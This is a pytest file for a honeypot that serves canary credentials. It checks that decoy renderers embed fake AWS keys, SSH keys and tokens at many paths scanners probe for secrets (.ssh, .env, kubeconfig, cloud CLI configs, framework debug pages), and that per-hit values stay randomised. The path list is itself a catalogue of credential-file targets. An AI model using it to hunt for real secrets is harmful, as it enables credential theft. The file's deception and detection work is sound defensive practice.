    ("/.ssh/id_ecdsa_sk", b"BEGIN OPENSSH PRIVATE KEY"),
    # `.pem`-suffixed key/cert variants — cloud-console-downloaded key
    # convention + mixed ssh/tls filename convention. Same private-key
    # body served for all so a scanner grepping `BEGIN OPENSSH PRIVATE
    # KEY` gets what it was looking for regardless of the requested name.
    ("/.ssh/cert.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/client.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/identity.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_rsa.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_ed25519.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/key.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/home/ubuntu/.ssh/cert.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/home/ec2-user/.ssh/cert.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/home/deploy/.ssh/cert.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/root/.ssh/cert.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/home/ubuntu/.ssh/id_rsa.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    # Web-server TLS key filenames — same private-key body as the `.pem`
    # set above. These are the names a TLS listener's key carries on
    # disk, and they answered 404 while the `.ssh/` filenames the same
    # sweep walks issued a canary.
    ("/server.key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/server.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/privatekey.key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/private-key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/host.key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/localhost.key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/key.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/privkey.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/ssl/server.key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/ssl/localhost.key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/ssl/private.key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/ssl/key.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/ssl/privkey.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/certs/server.key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/certs/privkey.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/private/server.key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/keys/server.key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/keys/private.pem", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/nginx/ssl/server.key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/conf/ssl/server.key", b"BEGIN OPENSSH PRIVATE KEY"),
    # Common scanner-dict typo for known_hosts — same render as the canonical.
    ("/.ssh/know_hosts", b"203.0.113.99 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFAKE"),
    ("/authorized_keys", b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFAKE"),
    ("/.ssh/authorized_keys2", b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFAKE"),
    ("/static/.ssh/authorized_keys", b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFAKE"),
    # The config + known_hosts traps are the other half of the IP↔key
    # pairing — without them, a harvested /id_rsa has no target to
    # replay against, so the canary can't fire.
    ("/.ssh/config", b"HostName 203.0.113.99"),
    ("/.ssh/config", b"IdentityFile ~/.ssh/id_rsa"),
    ("/.ssh/known_hosts", b"203.0.113.99 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFAKE"),
    ("/known_hosts", b"203.0.113.99 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFAKE"),
    ("/.netrc", b"login deploybot42"),
    ("/.git-credentials", b"https://deploybot42:"),
    ("/root/.git-credentials", b"https://deploybot42:"),
    ("/home/.git-credentials", b"https://deploybot42:"),
    ("/.npmrc", b"p@ssCanaryValue"),
    ("/root/.npmrc", b"p@ssCanaryValue"),
    ("/home/.npmrc", b"p@ssCanaryValue"),
    ("/root/.docker/config.json", b'"auths"'),
    ("/home/.docker/config.json", b'"auths"'),
    # Node.js dependency manifest set — canary userinfo on every URL.
    ("/yarn.lock", b"deploybot42:p%40ssCanaryValue@npm.internal-tools.lan"),
    ("/yarn.lock.bak", b"deploybot42:p%40ssCanaryValue@npm.internal-tools.lan"),
    ("/package-lock.json", b"deploybot42:p%40ssCanaryValue@npm.internal-tools.lan"),
    ("/package-lock.json.bak", b"deploybot42:p%40ssCanaryValue@npm.internal-tools.lan"),
    ("/var/backups/npm/package-lock.json.old", b"deploybot42:p%40ssCanaryValue@npm.internal-tools.lan"),
    ("/package.json", b"deploybot42:p%40ssCanaryValue@npm.internal-tools.lan"),
    ("/.yarnrc", b'"//npm.internal-tools.lan/:_authToken" "p@ssCanaryValue"'),
    ("/.yarnrc.yml", b'npmAuthToken: "p@ssCanaryValue"'),
    ("/.pypirc", b"username = deploybot42"),
    ("/api/v4/user", b'"username": "deploybot42"'),
    ("/users/sign_in", b"<title>Sign in"),
    # AI credential config files — the "probably-doesn't-make-sense"
    # caveat lives in server.py above render_openai_config_json. The
    # AWS canary value still gets embedded and shipped; field names are
    # OpenAI / Anthropic / Cursor-shaped so a grep-by-field scanner
    # still harvests it, even though a prefix-filter (sk-...) would
    # reject it.
    ("/.openai/config.json", b'"api_key": "AKIAFAKEEXAMPLE01"'),
    ("/.anthropic/config.json", b'"auth_token": "AKIAFAKEEXAMPLE01"'),
    ("/.cursor/mcp.json", b'"GITHUB_PERSONAL_ACCESS_TOKEN": "AKIAFAKEEXAMPLE01"'),
    # Symfony dev-mode profiler — AWS canary in $_ENV, Symfony-flavored
    # `APP_SECRET`/`DATABASE_URL`/`MAILER_DSN` next to it so a
    # field-keyed harvester picks the canary regardless of which env
    # var it grepped for.
    ("/_profiler/phpinfo", b"AKIAFAKEEXAMPLE01"),
    ("/_profiler/phpinfo", b"APP_SECRET"),
    ("/_profiler/phpinfo", b"DATABASE_URL"),
    ("/_profiler/phpinfo.php", b"AKIAFAKEEXAMPLE01"),
    ("/app_dev.php/_profiler/phpinfo", b"AKIAFAKEEXAMPLE01"),
    ("/app_dev.php/_profiler/phpinfo.php", b"AKIAFAKEEXAMPLE01"),
    ("/symfony/_profiler/phpinfo", b"AKIAFAKEEXAMPLE01"),
    ("/frontend_dev.php/_profiler/phpinfo", b"AKIAFAKEEXAMPLE01"),
    # Profiler dashboard endpoints — same renderer; bytes-grep
    # harvesters land on the canary regardless of dashboard chrome.
    ("/_profiler/latest", b"AKIAFAKEEXAMPLE01"),
    ("/_profiler/search", b"AKIAFAKEEXAMPLE01"),
    ("/_profiler/", b"AKIAFAKEEXAMPLE01"),
    # Bare `/_profiler` (no trailing slash) — recurring scanner probe;
    # earlier revisions of the trap only matched the trailing-slash form
    # so the bare shape fell into `not-handled`. Same render.
    ("/_profiler", b"AKIAFAKEEXAMPLE01"),
    ("/app_dev.php/_profiler", b"AKIAFAKEEXAMPLE01"),
    ("/symfony/_profiler", b"AKIAFAKEEXAMPLE01"),
    ("/frontend_dev.php/_profiler", b"AKIAFAKEEXAMPLE01"),
    ("/app_dev.php/_profiler/latest", b"AKIAFAKEEXAMPLE01"),
    ("/symfony/_profiler/search", b"AKIAFAKEEXAMPLE01"),
    ("/frontend_dev.php/_profiler/latest", b"AKIAFAKEEXAMPLE01"),
    # Laravel Ignition dev-mode error page — AWS canary in the env
    # block alongside `APP_KEY` / `DB_PASSWORD` / `MAIL_PASSWORD`
    # / `REDIS_PASSWORD` per-hit synthetic values.
    ("/_ignition/execute-solution", b"AKIAFAKEEXAMPLE01"),
    ("/_ignition/execute-solution", b"APP_KEY"),
    ("/_ignition/execute-solution", b"DB_PASSWORD"),
    ("/_ignition/execute-solution", b"MAIL_PASSWORD"),
    ("/_ignition/execute-solution", b"Ignition"),
    ("/api/_ignition/execute-solution", b"AKIAFAKEEXAMPLE01"),
    ("/backend/_ignition/execute-solution", b"AKIAFAKEEXAMPLE01"),
    ("/_ignition/health-check", b"AKIAFAKEEXAMPLE01"),
    ("/_ignition/scripts/ignition.js", b"AKIAFAKEEXAMPLE01"),
    # Symfony `parameters.yml` — YAML body has the canary in both
    # `aws_*` keys and the `_profiler/open` endpoint reuses the
    # renderer.
    ("/parameters.yml", b"aws_access_key_id: 'AKIAFAKEEXAMPLE01'"),
    ("/parameters.yml", b"database_password:"),
    ("/parameters.yml", b"mailer_password:"),
    ("/config/parameters.yml", b"aws_access_key_id: 'AKIAFAKEEXAMPLE01'"),
    ("/app/config/parameters.yml", b"aws_access_key_id: 'AKIAFAKEEXAMPLE01'"),
    ("/_profiler/open", b"aws_access_key_id: 'AKIAFAKEEXAMPLE01'"),
    ("/app_dev.php/_profiler/open", b"aws_access_key_id: 'AKIAFAKEEXAMPLE01'"),
    # Yii2 debug toolbar config panel — canary in `$_ENV` table and
    # `components.db.*` rows.
    ("/debug/default/view", b"AKIAFAKEEXAMPLE01"),
    ("/debug/default/view", b"db.dsn"),
    ("/debug/default/view", b"mailer.transport.password"),
    ("/debug/default/view.html", b"AKIAFAKEEXAMPLE01"),
    ("/web/debug/default/view", b"AKIAFAKEEXAMPLE01"),
    ("/frontend/web/debug/default/view", b"AKIAFAKEEXAMPLE01"),
    ("/backend/web/debug/default/view", b"AKIAFAKEEXAMPLE01"),
    ("/sapi/debug/default/view", b"AKIAFAKEEXAMPLE01"),
    ("/debug/default/db-explain", b"AKIAFAKEEXAMPLE01"),
    # Niche cloud-provider credential files
    ("/.oci/config", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.oci/oci_api_key.pem", b"QUtJQUZBS0VFWEFNUExF"),
    ("/.config/hcloud/cli.toml", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.hcloud.toml", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.config/civo/civo.json", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.config/exoscale/exoscale.toml", b"AKIAFAKEEXAMPLE01"),
    ("/.config/exoscale/exoscale.toml", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.config/scw/config.yaml", b"AKIAFAKEEXAMPLE01"),
    ("/.config/scw/config.yaml", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.config/scaleway/config.yaml", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.fly/auth.yml", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.ovh.conf", b"AKIAFAKEEXAMPLE01"),
    ("/.ovh.conf", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.config/openstack/clouds.yaml", b"AKIAFAKEEXAMPLE01"),
    ("/.config/openstack/clouds.yaml", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.terraform.d/credentials.tfrc.json", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.terraformrc", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.pulumi/credentials.json", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.config/doctl/config.yaml", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.linode-cli", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.s3cfg", b"AKIAFAKEEXAMPLE01"),
    ("/.s3cfg", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.passwd-s3fs", b"AKIAFAKEEXAMPLE01"),
    ("/.passwd-s3fs", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.cargo/credentials", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.gem/credentials", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.config/gh/hosts.yml", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.config/op/config", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/etc/cloudflared/config.yml", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/etc/wireguard/wg0.conf", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/etc/headscale/config.yaml", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    # Mail-service .env traps — AWS canary embedded alongside service-specific keys
    ("/sendgrid/.env", b"AKIAFAKEEXAMPLE01"),
    ("/sendgrid/.env", b"SENDGRID_API_KEY=SG."),
    ("/postmark/.env", b"AKIAFAKEEXAMPLE01"),
    ("/postmark/.env", b"POSTMARK_SERVER_TOKEN="),
    ("/mailjet/.env", b"AKIAFAKEEXAMPLE01"),
    ("/mailjet/.env", b"MJ_APIKEY_PUBLIC="),
    ("/mailjet/.env", b"MJ_APIKEY_PRIVATE="),
    ("/brevo/.env", b"AKIAFAKEEXAMPLE01"),
    ("/brevo/.env", b"BREVO_API_KEY=xkeysib-"),
    ("/mailgun/.env", b"AKIAFAKEEXAMPLE01"),
    ("/mailgun/.env", b"MAILGUN_API_KEY=key-"),
    ("/mailgun/.env", b"MAILGUN_DOMAIN="),
    ("/mailing/.env", b"AKIAFAKEEXAMPLE01"),
    ("/mail/.env", b"AKIAFAKEEXAMPLE01"),
    ("/mailserver/.env", b"AKIAFAKEEXAMPLE01"),
    # Azure CLI credential / profile cache — AWS canary embeds in the
    # credential-bearing slots harvesters actually grab. Path keys are
    # lowercased to match the case-insensitive `_TRAP_BY_PATH` lookup;
    # real filenames are camelCase (azureProfile.json, accessTokens.json)
    # and the dispatcher lowers them before lookup.
    ("/.azure/azureprofile.json", b"AKIAFAKEEXAMPLE01"),
    ("/.azure/azureprofile.json", b'"type": "servicePrincipal"'),
    ("/.azure/accesstokens.json", b"AKIAFAKEEXAMPLE01"),
    ("/.azure/accesstokens.json", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.azure/accesstokens.json", b'"tokenType": "Bearer"'),
    ("/.azure/msal_token_cache.json", b"AKIAFAKEEXAMPLE01"),
    ("/.azure/msal_token_cache.json", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.azure/msal_token_cache.json", b'"credential_type": "RefreshToken"'),
    ("/.azure/service_principal_entries.json", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.azure/service_principal_entries.json", b'"client_secret"'),
    ("/.azure/config", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/.azure/config", b"[storage]"),
    ("/.azure/clouds.config", b"[AzureCloud]"),
    # `~/.kube/config` — bearer token / client-cert pair / EKS exec
    # block with the AWS canary in `AWS_ACCESS_KEY_ID` env.
    ("/.kube/config", b"AKIAFAKEEXAMPLE01"),
    ("/.kube/config", b"aws-iam-authenticator"),
    ("/.kube/config", b"client.authentication.k8s.io/v1beta1"),
    ("/.kube/config", b"AWS_ACCESS_KEY_ID"),
    ("/root/.kube/config", b"AKIAFAKEEXAMPLE01"),
    ("/home/ubuntu/.kube/config", b"AKIAFAKEEXAMPLE01"),
    ("/kubeconfig", b"AKIAFAKEEXAMPLE01"),
    ("/kubeconfig.yaml", b"AKIAFAKEEXAMPLE01"),
    ("/.kube/kubeconfig", b"AKIAFAKEEXAMPLE01"),
    # Alias variants observed in the same probe dictionaries — leading-dot,
    # dash-separated, kubectl-file, subdir-prefix, Rancher-download-endpoint.
    ("/.kubeconfig", b"AKIAFAKEEXAMPLE01"),
    ("/kube-config", b"AKIAFAKEEXAMPLE01"),
    ("/kubectl.yaml", b"AKIAFAKEEXAMPLE01"),
    ("/config/kubeconfig", b"AKIAFAKEEXAMPLE01"),
    ("/admin/kubeconfig", b"AKIAFAKEEXAMPLE01"),
    ("/kubernetes/config", b"AKIAFAKEEXAMPLE01"),
    ("/api/v1/clusters/kubeconfig/k8s", b"AKIAFAKEEXAMPLE01"),
    # `/kubernetes/secrets.yaml` and family — Secret manifest with base64
    # AWS canary in `data:` plus plaintext canary in the Deployment `env:`.
    # Base64 blob assertions use the encoded form of the fixture AWS key.
    ("/kubernetes/secrets.yaml", b"AKIAFAKEEXAMPLE01"),
    ("/kubernetes/secrets.yaml", b"kind: Secret"),
    ("/kubernetes/secrets.yaml", b"kind: Deployment"),
    ("/kubernetes/secrets.yaml", b"kind: ConfigMap"),
    # Base64 of the fixture `AKIAFAKEEXAMPLE01` — proves the Secret `data`
    # block carries the canary in base64 form as a real Secret does.
    ("/kubernetes/secrets.yaml", b"QUtJQUZBS0VFWEFNUExFMDE="),
    ("/kubernetes.yaml", b"AKIAFAKEEXAMPLE01"),
    ("/kubernetes.yml", b"AKIAFAKEEXAMPLE01"),
    ("/kubernetes/secret.yaml", b"AKIAFAKEEXAMPLE01"),
    ("/kubernetes/deployment.yaml", b"AKIAFAKEEXAMPLE01"),
    ("/kubernetes/configmap.yaml", b"AKIAFAKEEXAMPLE01"),
    ("/k8s/secrets.yaml", b"AKIAFAKEEXAMPLE01"),
    ("/k8s/deployment.yaml", b"AKIAFAKEEXAMPLE01"),
    # `wp-content/debug.log` — WP-shaped PHP fatal-error trace with a
    # wp-config context block; AWS canary in the tail, DB creds are
    # per-hit synthetic.
    ("/wp-content/debug.log", b"AKIAFAKEEXAMPLE01"),
    ("/wp-content/debug.log", b"PHP Fatal error"),
    ("/wp-content/debug.log", b"DB_PASSWORD"),
    ("/wp-content/debug.log", b"AUTH_KEY"),
    ("/wp-content/debug.log", b"wp-config.php"),
    ("/wordpress/wp-content/debug.log", b"AKIAFAKEEXAMPLE01"),
    ("/blog/wp-content/debug.log", b"AKIAFAKEEXAMPLE01"),
    ("/var/www/html/wp-content/debug.log", b"AKIAFAKEEXAMPLE01"),
    # ASP.NET Trace.axd detail view — AWS canary lands in three
    # natural slots at once so the response carries a credential
    # whichever fields the scraper grabs.
    ("/trace.axd", b"AKIAFAKEEXAMPLE01"),
    ("/trace.axd", b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/trace.axd", b"AWS_ACCESS_KEY_ID"),
    ("/trace.axd", b"AWS4-HMAC-SHA256 Credential=AKIAFAKEEXAMPLE01"),
    ("/trace.axd", b"AwsProfile"),
    ("/trace.axd", b"Server Variables"),
    ("/trace.axd", b".ASPXAUTH"),
    ("/trace.axd/", b"AKIAFAKEEXAMPLE01"),
])
def test_canary_trap_renderers_embed_canary(path, needle):
    trap = tbenv._TRAP_BY_PATH[path]
    body = trap.render(FAKE_TRACEBIT)
    assert needle in body, f"expected {needle!r} in rendered {path}; got {body[:200]!r}"


@pytest.mark.parametrize("path", [
    "/wp-config.php",
    "/wp-config.php.old",
    "/application.properties",
    "/application.yml",
    "/.env.production",
    "/.env.vault",
    "/mailer/.env",
    "/debug/pprof/heap",
    "/phpinfo.php",
    "/.github/workflows/ci.yml",
    "/.gitlab-ci.yml",
    "/jenkinsfile",
    "/bitbucket-pipelines.yml",
    "/appveyor.yml",
    # Framework dev-mode debug surfaces also use per-hit synthetic DB /
    # mailer passwords — assert no fixed literal sneaks back in.
    "/_profiler/phpinfo",
    "/app_dev.php/_profiler/phpinfo",
    "/_profiler/latest",
    "/_profiler/search",
    "/parameters.yml",
    "/app/config/parameters.yml",
    "/_profiler/open",
    "/debug/default/view",
    "/frontend/web/debug/default/view",
    # Laravel Ignition page emits per-hit APP_KEY / DB_PASSWORD /
    # MAIL_PASSWORD / REDIS_PASSWORD.
    "/_ignition/execute-solution",
    "/api/_ignition/execute-solution",
    "/backend/_ignition/execute-solution",
    "/_ignition/health-check",
    "/sendgrid/.env",
    "/postmark/.env",
    "/mailjet/.env",
    "/brevo/.env",
    "/mailgun/.env",
    "/mailing/.env",
    "/mail/.env",
    "/mailserver/.env",
    # Azure CLI renderers emit per-hit synthetic tenant / subscription /
    # client / installation / home_account / storage-account / username
    # identifiers — any fixed string across calls would turn the .azure/
    # cache files into a fleet fingerprint.
    "/.azure/azureprofile.json",
    "/.azure/accesstokens.json",
    "/.azure/msal_token_cache.json",
    "/.azure/service_principal_entries.json",
    "/.azure/config",
    "/.azure/clouds.config",
    # kubeconfig bearer token / CA / client-cert / client-key blobs
    # must be per-hit random; account-id / cluster-id also randomised.
    "/.kube/config",
    "/root/.kube/config",
    "/kubeconfig",
    # WP debug.log — per-hit DB_PASSWORD / AUTH_KEY / SECURE_AUTH_KEY /
    # LOGGED_IN_KEY so the body doesn't fingerprint the fleet.
    "/wp-content/debug.log",
    "/var/www/html/wp-content/debug.log",
    # Magento env.php — per-hit crypt.key, DB password, session password,
    # AMQP password, admin_url_secret, admin frontName all randomised so
    # nothing pins the fleet to a single fingerprint.
    "/app/etc/env.php",
    "/magento/app/etc/env.php",
    "/var/www/html/app/etc/env.php",
    # Trace.axd detail view carries a per-hit DbConnectionString +
    # per-hit .ASPXAUTH cookie / __VIEWSTATE / signature so identical
    # sensors don't ship an identical body across the fleet.
    "/trace.axd",
])
def test_canary_trap_renderers_do_not_embed_fixed_password_literal(path):
    # Regression: the ``h6T!9pq2Wz@LmRnV`` / ``prod_rw`` DB-password literal
    # that used to be baked into these renderers acted as a cross-sensor
    # fingerprint — a scanner pulling /wp-config.php and /application.yml from
    # different hosts could confirm they were the same honeypot operator by
    # matching on the shared literal. DB-cred canaries aren't a thing in
    # Tracebit Community today (gitlab-username-password only fires against the
    # specific hosted gitlab URL, not arbitrary MySQL/Postgres endpoints), so
    # we substitute a per-hit random value instead. Assert the old literal is
    # gone AND that two renders produce different passwords.
    trap = tbenv._TRAP_BY_PATH[path]
    body_1 = trap.render(FAKE_TRACEBIT)
    body_2 = trap.render(FAKE_TRACEBIT)
    for fingerprint in (b"h6T!9pq2Wz@LmRnV", b"h6T!9pq2Wz"):
        assert fingerprint not in body_1, f"{path!r} still embeds fixed DB password literal"
    # Passwords generated from secrets.token_urlsafe(16) are ~22 chars — the
    # rendered bodies should differ somewhere. (Same AWS canary mock is used
    # for both, so anything that varies is necessarily the DB password.)
    assert body_1 != body_2, f"{path!r} renders identically across calls — password not randomized"


@pytest.mark.parametrize("path,svc_marker", [
    ("/sendgrid/.env", b"SENDGRID_API_KEY=SG."),
    ("/postmark/.env", b"POSTMARK_SERVER_TOKEN="),
    ("/mailjet/.env", b"MJ_APIKEY_PUBLIC="),
    ("/brevo/.env", b"BREVO_API_KEY=xkeysib-"),
    ("/mailgun/.env", b"MAILGUN_API_KEY=key-"),
])
def test_mail_service_env_renders_service_specific_key(path, svc_marker):
    trap = tbenv._TRAP_BY_PATH[path]
    body = trap.render(FAKE_TRACEBIT)
    assert svc_marker in body, f"{path} should contain {svc_marker!r}"
    assert b"AWS_ACCESS_KEY_ID=" in body, f"{path} should also embed AWS canary"
    assert b"SMTP_HOST=" in body, f"{path} should contain SMTP config"
    assert b"DATABASE_URL=" in body, f"{path} should contain DB URL"


def test_mail_service_env_paths_produce_different_content():
    sendgrid_trap = tbenv._TRAP_BY_PATH["/sendgrid/.env"]
    postmark_trap = tbenv._TRAP_BY_PATH["/postmark/.env"]
    sg_body = sendgrid_trap.render(FAKE_TRACEBIT)
    pm_body = postmark_trap.render(FAKE_TRACEBIT)
    assert b"SENDGRID_API_KEY" in sg_body
    assert b"POSTMARK_SERVER_TOKEN" in pm_body
    assert b"SENDGRID_API_KEY" not in pm_body
    assert b"POSTMARK_SERVER_TOKEN" not in sg_body


@pytest.mark.parametrize("path,svc_marker", [
    # Compound `<name>.env` — bare + app-layout webroot prefix.
    # Broad-dictionary secret hunters walk these alongside the canonical
    # `/<service>/.env` shape, and each must route to the same
    # service-specific renderer so the payload contains the API-key line
    # the scanner is grepping for.
    ("/sendgrid.env",              b"SENDGRID_API_KEY=SG."),
    ("/mailjet.env",               b"MJ_APIKEY_PUBLIC="),
    ("/mailgun.env",               b"MAILGUN_API_KEY=key-"),
    ("/postmark.env",              b"POSTMARK_SERVER_TOKEN="),
    ("/brevo.env",                 b"BREVO_API_KEY=xkeysib-"),
    ("/app/mailjet.env",           b"MJ_APIKEY_PUBLIC="),
    ("/api/sendgrid.env",          b"SENDGRID_API_KEY=SG."),
    ("/backend/mailgun.env",       b"MAILGUN_API_KEY=key-"),
    ("/config/env/mailjet.env",    b"MJ_APIKEY_PUBLIC="),
    ("/config/mailer/postmark.env", b"POSTMARK_SERVER_TOKEN="),
    ("/api/smtp/sendgrid.env",     b"SENDGRID_API_KEY=SG."),
    ("/srv/mailgun.env",           b"MAILGUN_API_KEY=key-"),
    ("/private/brevo.env",         b"BREVO_API_KEY=xkeysib-"),
])
def test_mail_service_compound_env_paths_render_service_specific(path, svc_marker):
    trap = tbenv._TRAP_BY_PATH.get(path)
    assert trap is not None and trap.name == "mail-service-env", (
        f"{path!r} should dispatch to mail-service-env, got {trap and trap.name!r}"
    )
    body = trap.render(FAKE_TRACEBIT)
    assert svc_marker in body, f"{path} should contain {svc_marker!r}"
    assert b"AWS_ACCESS_KEY_ID=" in body


def test_mail_service_compound_paths_do_not_clobber_env_production():
    # The `_ENV_LEAF_NAMES` cross-product used to skip mail-service names,
    # but env-production and mail-service-env can still overlap on
    # generated compound paths if a future edit expands leaf names to
    # cover `sendgrid` / `mailjet` / `...`. Guard against silent
    # clobbering: `/<prefix>/<mail-service>.env` must stay routed to
    # mail-service-env so the response carries the service-specific
    # credential shape.
    for prefix in ("/app/", "/api/", "/backend/", "/config/env/"):
        for service in ("sendgrid", "mailjet", "mailgun", "postmark", "brevo"):
            path = f"{prefix}{service}.env"
            trap = tbenv._TRAP_BY_PATH.get(path)
            assert trap is not None and trap.name == "mail-service-env", (
                f"{path!r} should stay mail-service-env, got {trap and trap.name!r}"
            )


@pytest.mark.parametrize("path", [
    "/yarn.lock",
    "/yarn.lock.bak",
    "/package-lock.json",
    "/package-lock.json.bak",
    "/var/backups/npm/package-lock.json.old",
])
def test_node_deps_lockfiles_have_per_hit_unique_integrity(path):
    # Each render synthesises a fresh sha512 integrity hash per package
    # (`_fake_npm_integrity()`); two adjacent renders on different sensors
    # would otherwise share the same lockfile body and turn the fleet into
    # a single fingerprint. Same rule as the wp-config DB-password
    # regression — credential-shaped fields stay per-hit unique.
    trap = tbenv._TRAP_BY_PATH[path]
    body_1 = trap.render(FAKE_TRACEBIT)
    body_2 = trap.render(FAKE_TRACEBIT)
    assert b"sha512-" in body_1, f"{path!r} should embed sha512- integrity hashes"
    assert body_1 != body_2, f"{path!r} renders identically across calls — integrity not randomized"


def test_htpasswd_renders_bcrypt_shape_with_canary_username():
    body = tbenv.render_htpasswd(FAKE_TRACEBIT).decode("utf-8")
    lines = body.strip().splitlines()
    assert len(lines) == 3
    users = [ln.split(":", 1)[0] for ln in lines]
    assert users == ["deploybot42", "admin", "backup"]
    for ln in lines:
        user, hash_ = ln.split(":", 1)
        # `$2y$10$` prefix + 53 chars (22 salt + 31 digest) = 60 total
        assert hash_.startswith("$2y$10$"), f"hash for {user!r} not bcrypt-shaped: {hash_!r}"
        assert len(hash_) == 60, f"hash for {user!r} wrong length: {len(hash_)}"


def test_htpasswd_hash_is_per_hit_unique():
    # Two consecutive renders must produce different hashes — a fleet-wide
    # fixed `$2y$10$...` literal would turn the file into a single
    # fingerprint across every sensor, the same regression that hit
    # wp-config / phpinfo / .env.production in April 2026.
    body_1 = tbenv.render_htpasswd(FAKE_TRACEBIT)
    body_2 = tbenv.render_htpasswd(FAKE_TRACEBIT)
    assert body_1 != body_2, "htpasswd hashes are not per-hit unique"


def test_render_bash_history_embeds_canary_export_block():
    body = tbenv.render_bash_history(FAKE_TRACEBIT).decode("utf-8")
    assert "export AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in body
    assert "export AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    assert "export AWS_SESSION_TOKEN=FwoGZXIvYXdzEXAMPLEFAKE=" in body
    # The believability hinge: the canary export trio is followed by an
    # `aws ...` invocation, so harvesters that parse for "command after
    # export" still pick the canary up.
    assert "aws sts get-caller-identity" in body
    assert "aws s3 cp" in body


def test_render_bash_history_is_per_hit_unique():
    # Two adjacent renders must differ — the renderer randomizes a
    # short commit SHA, a PR number, an SSH jump port, an S3 object
    # key, and the DB password. A fixed body would let scanners
    # cross-sensor fingerprint our fleet.
    body1 = tbenv.render_bash_history(FAKE_TRACEBIT)
    body2 = tbenv.render_bash_history(FAKE_TRACEBIT)
    assert body1 != body2


def test_render_bash_history_does_not_embed_fixed_db_password():
    # Same fleet-fingerprint regression that hit wp-config/application.yml
    # in April 2026 — plaintext DB-password literals must stay per-hit
    # synthetic.
    body1 = tbenv.render_bash_history(FAKE_TRACEBIT).decode("utf-8")
    body2 = tbenv.render_bash_history(FAKE_TRACEBIT).decode("utf-8")
    for fingerprint in ("h6T!9pq2Wz@LmRnV", "h6T!9pq2Wz"):
        assert fingerprint not in body1
    # The two psql/mysql lines carry a per-hit password. Pull them and
    # confirm they differ across renders.
    def _pw(body: str) -> str:
